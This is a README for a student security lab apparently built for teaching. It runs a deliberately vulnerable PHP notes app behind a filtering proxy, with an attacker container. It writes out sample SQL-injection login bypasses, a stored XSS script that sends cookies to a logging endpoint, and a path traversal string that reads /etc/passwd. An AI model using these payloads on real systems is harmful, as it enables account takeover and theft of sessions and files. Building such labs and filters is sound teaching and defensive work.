# QuickNotes - Vulnerability Demonstration & Mitigation via Docker

This project demonstrates how to secure a vulnerable web application using a proxy-based protection mechanism. The setup includes a vulnerable service, a proxy filter, and an attacker node, all orchestrated with Docker.

## Architecture

The project includes three Docker containers:

- **vuln_web**: A PHP-based web application with known vulnerabilities.
- **proxy**: A Python-based HTTP proxy that filters and blocks SQLi, XSS, and path traversal attacks.
- **attacker**: An interactive node used to simulate and test exploits against the vulnerable web app.

## Vulnerabilities Demonstrated

- **SQL Injection (SQLi)**: Allows bypassing authentication using inputs like:
  - `' OR '1'='1`
  - `' OR 1=1--`
  - `' OR 1=1 LIMIT 1 OFFSET 1--` (to target a second user)
- **Stored Cross-Site Scripting (XSS)**: Allows injecting scripts through the bug report system, e.g.:
  - `<script>fetch('http://localhost:8000/log?cookie='+document.cookie);</script>`
- **Path Traversal**: Exploit a flaw in `note.php` that allows reading arbitrary files by manipulating the filename:
  - `../../../../etc/passwd`

## Features

- Dynamic filter toggling at runtime via `/config` endpoint on the proxy
- All attacks are demonstrated via the `attacker` container 

## Setup Instructions

### Requirements

- Docker
- Docker Compose
- GNU Make

### Commands

| Command                   | Description                                           |
|---------------------------|-------------------------------------------------------|
| `make up`                 | Builds and starts `vuln_web` and `proxy`              |
| `make interactive-attack` | Starts the attacker container with interactive CLI    |
| `make attack`             | Starts the attack                                     |
| `make down`               | Stops all containers and deletes volumes + notes      |
| `make restart`            | Restarts everything from a clean state                |
| `make enable-filters`     | Enables SQLi, XSS, and path traversal filters         |
| `make disable-filters`    | Disables all security filters                         |
| `make check-config`       | Prints current active filters from the proxy          |

## Access

- Web Application: [http://localhost:8888]

## Running the scenario

1. Open a terminal and run `make up` to start the vulnerable web app and the proxy.
2. Open another terminal and start the attack with `make attack`. The attack filters are on by default, so the attack should not succeed.
3. Disable filters with `make disable-filters`.
4. Start attack with `make attack`. Now that the filters are disabled, the attack should succeed. 

Additional notes: 
- if you want to test the attacks yourself, you can use the web app or `make interactive-attack` and write the injection for each vulnerability.
- (important) in any of these cases, for the XSS attack to succeed, the admin needs to login in the web app and visit the page "Bug Reports". To do so, you can log in in the web app with the credentials username = "admin", password = "admin" and then click on "View bug reports".

## Author

- Student: **Anna Scarzella**
- Professor: [@auino](https://github.com/auino)

